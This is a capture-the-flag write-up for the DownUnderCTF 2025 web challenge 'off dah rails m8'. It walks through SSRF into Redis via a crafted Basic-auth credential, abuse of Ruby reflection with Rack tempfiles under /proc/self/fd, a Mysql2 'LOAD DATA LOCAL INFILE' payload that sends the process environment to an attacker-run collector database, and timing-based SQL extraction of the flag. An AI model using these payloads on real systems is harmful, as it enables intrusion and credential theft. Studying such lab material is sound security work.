# off dah rails m8: a gateway that kept going

*DownUnderCTF 2025 · web · 5 solves*

The handout contains a Go API gateway, a Rails app, Redis, and a MariaDB setup script. The flag lives in a database table. We start without valid credentials, so the first problem is getting past the gateway. After that, we need a way to make Rails run a database query and return information from it.

> **Idea:** make the gateway create a Redis login token, use that login to make Rails construct a MySQL client, and have the client send us the database credentials. Then recover the flag by making queries sleep for a time determined by its contents.

## The request that was rejected—and still ran

HTTP Basic authentication carries a base64-encoded `username:password` pair. The Go gateway uses the username as a Redis key and compares the password with its stored value:

```go
ar, err := ValidateAuthToken(req)
if err != nil || !ar {
    http.Error(w, "invalid authentication token", http.StatusUnauthorized)
}
// execution continues
```

That missing `return` is the first opening. The gateway has already written a 401 to its client, but it still builds a new URL and sends the request onward.

It does so by interpolating raw Basic-auth fields into the URL:

```go
ba = u + ":" + p + "@"
return fmt.Sprintf("http://%s%s%s", ba, req.Host, req.URL.RequestURI()), nil
```

Then a regex is meant to rewrite every destination to Rails:

```go
regexp.MustCompile(`^(https?://)(.*)(/.*)$`)
```

A raw `@` in the credentials lets us introduce a different destination, and `#` starts a URL fragment. A newline inside that fragment prevents the anchored regex from matching because `.` does not cross newlines. The challenge's Go URL parser accepts the newline there, so the URL remains pointed at Redis. With the external request method changed to `SET`, the decoded Basic credential is:

```text
mr:fatmonke@127.0.0.1:6379/hacker-user#\n
```

The `\n` above represents an actual newline in the decoded credential. Everything after `#`, including the gateway's appended original host and path, is part of the fragment and is not sent in the outbound HTTP request. The connection goes to `127.0.0.1:6379`, the target's own Redis service. This is server-side request forgery (SSRF): our input makes the server contact an internal destination.

Redis accepts inline, space-separated commands. The outbound HTTP request line also happens to be a valid Redis command:

```text
SET /hacker-user HTTP/1.1
```

Here `SET` is the command, `/hacker-user` is the key, and `HTTP/1.1` is the value. That creates a usable Basic-auth credential: username `/hacker-user`, password `HTTP/1.1`. Redis does not need to understand the rest as HTTP for this write to happen. The original request still gets a 401, so its status alone does not tell us whether the write worked.

## Turning Rack's temp file into a configuration file

Rails checks credentials against the same Redis store, so the new token passes both checks. Its controller loads a JSON file chosen by the request and constructs the class named inside it. The relevant operations are:

```ruby
config_hash = JSON.load_file(params[:config])
config_hash["type"].constantize.new(config_hash["arg"])
```

`constantize` turns a string such as `Mysql2::Client` into a Ruby class; `.new` calls its constructor with our options. This is reflection: choosing code by name at runtime. The controller does not restrict which class the JSON may name.

I still needed to put that JSON somewhere Rails could read. In the reproduced environment, Rack, the layer handling web requests for Rails, parses a multipart upload before Rails rejects the nonexistent `POST /upload` route. The upload leaves an open temporary file in the Puma server process.

A file descriptor (FD) is the process's numeric handle for an open file. On Linux, `/proc/self/fd/<n>` gives that process a path to its open descriptor, even after the temporary filename has been unlinked. The solver submits these paths as `config` until the controller successfully loads the uploaded JSON. This depends on the file remaining open long enough for the follow-up request.

`Mysql2::Client` gives the constructor a useful side effect: it connects to a database and runs an `init_command`. With `local_infile` enabled, `LOAD DATA LOCAL INFILE` transfers a file from the **client** to the database server. The client here is inside Rails, so `/proc/self/environ` refers to the Rails process's environment. Pointing it at a MariaDB collector under my control copies that environment into a table I can read:

```json
{
  "type": "Mysql2::Client",
  "arg": {
    "host": "collector",
    "username": "exfil",
    "password": "exfil-pass",
    "database": "exfil",
    "local_infile": true,
    "init_command": "LOAD DATA LOCAL INFILE '/proc/self/environ' INTO TABLE leaks"
  }
}
```

That yields `DB_USER` and `DB_PASSWORD`. The startup script puts `FLAG` in the database and unsets it before launching Rails, which explains why the environment leak is only an intermediate step. The leaked account can `SELECT` from the challenge database. We can construct another MySQL client pointed at `127.0.0.1:3306`, but the controller returns only a success response, not query results. We need to read the answer indirectly.

## Reading two hex digits at a time

The event flag has ten hexadecimal characters after `DUCTF{`. The solver reads two at a time by turning their value into a delay. Its first query is:

```sql
SELECT SLEEP(
  CAST(CONV(SUBSTRING(flag, 7, 2), 16, 10) AS UNSIGNED) * 0.04
) FROM flag;
```

SQL string positions start at one, so position 7 is the first character after `DUCTF{`. `CONV(..., 16, 10)` converts the two hex digits to decimal, and `SLEEP` delays the query by that value times 0.04 seconds. For example, `6f` is 111, giving about 4.44 seconds of delay. The response time becomes a timing oracle: it reveals data even though the response body does not.

The solver first measures a `SLEEP(0)` control request, then queries positions 7, 9, 11, 13, and 15. It subtracts the control time before converting each measurement back into two hex digits:

```python
value = int((elapsed - baseline) / delay + 0.15)
```

Here `delay` is `0.04`, and the `0.15` cushion is part of the supplied solver's timing calculation. This is tuned for the local run. Extra latency can change a recovered byte; the solver checks that it is in range but does not independently verify the final flag. The gateway also has a ten-second timeout, so this encoding is not suitable for every possible byte value: `ff` would request 10.2 seconds before overhead.

The awkward operational detail is file-descriptor lifetime. My first version assumed the next Rack tempfile would have the next numerical FD. The gateway's connection handling made that false. The final solver searches forward from the last successful descriptor. It uploads the control and all five timing configurations in one multipart body, using the consecutive descriptors observed in that setup and reducing the chance of garbage collection closing a file between uploads. `--first-fd 13` comes from the local environment, not a Rails guarantee. Probing arbitrary low descriptors can block a worker if the path refers to a pipe.

```mermaid
flowchart LR
    A[Unauthenticated Go request] --> B[Redis SET creates Basic token]
    B --> C[Multipart upload becomes /proc/self/fd/N]
    C --> D[Mysql2 reflection]
    D --> E[LOCAL INFILE leaks DB credentials]
    E --> F[Timing queries recover flag]
```

[`solve.py`](solve.py) automates the complete chain. It uses a raw socket for the deliberate HTTP/Redis crossover, then ordinary HTTP only after a real Basic token exists.

## Reproduction notes

The organizer-published [challenge source](https://github.com/DownUnderCTF/Challenges_2025_Public/tree/main/web/off_dah_rails_m8) includes the static event configuration, while the downloadable [`off-dah-rails-m8.zip`](off-dah-rails-m8.zip) contains a placeholder `FAKE{...}` value in its embedded compose file. The screenshot below comes from the public source configuration, explicitly supplied to a local container; it is not a claim that the handout ZIP itself contains the event flag.

Run the following from this directory. The layout uses a challenge container and a separate MariaDB collector on one Docker network. Wait for the collector to finish initializing before running the `mysql` table-creation command, and wait for the target's services before starting the solver. The host needs a MySQL-compatible command-line client for the table setup:

```sh
unzip off-dah-rails-m8.zip -d /tmp/off-dah-rails
docker build -t ductf2025-off-dah-rails-local /tmp/off-dah-rails/off-dah-rails-m8
docker network create ductf-odr-net

docker run -d --rm --name ductf-odr-collector --network ductf-odr-net \
  --network-alias collector -p 33306:3306 \
  -e MARIADB_ROOT_PASSWORD=collector-root \
  -e MARIADB_DATABASE=exfil -e MARIADB_USER=exfil -e MARIADB_PASSWORD=exfil-pass \
  mariadb:10.11 --local-infile=1
mysql -h 127.0.0.1 -P 33306 -u exfil -pexfil-pass exfil \
  -e 'CREATE TABLE leaks (data LONGBLOB);'

docker run -d --rm --name ductf-odr-target --network ductf-odr-net -p 31349:1337 \
  -e ADMIN_TOKEN=2973c412991451d5c1b9741a22444007e73c3d1412f92a654d23ffadd63ccc45 \
  -e FLAG='DUCTF{6f1409b9f6}' \
  -e DB_USER=thefatcontroller \
  -e DB_PASSWORD=de13c3cc60e134ff099875230ebfb9e6480635d273a1fea9d6b31f5766b75f59 \
  ductf2025-off-dah-rails-local
```

The target reaches the collector as `collector:3306`; the solver reads the collector through host port 33306. These match the solver's defaults. The explicit flag and credentials above match the organizer's [public compose configuration](https://github.com/DownUnderCTF/Challenges_2025_Public/blob/main/web/off_dah_rails_m8/docker-compose.yml). The handout's `FAKE{...}` has a different prefix and length, so the unchanged solver's five timing queries do not recover that placeholder correctly.

Then run:

```sh
python3 -m pip install requests PyMySQL
python3 solve.py --host 127.0.0.1 --port 31349 --first-fd 13
```

The included capture shows five recovered two-digit chunks and the resulting flag matching the configured value:

![Local solver output, including the recovered suffix.](images/local-solver-run.png)
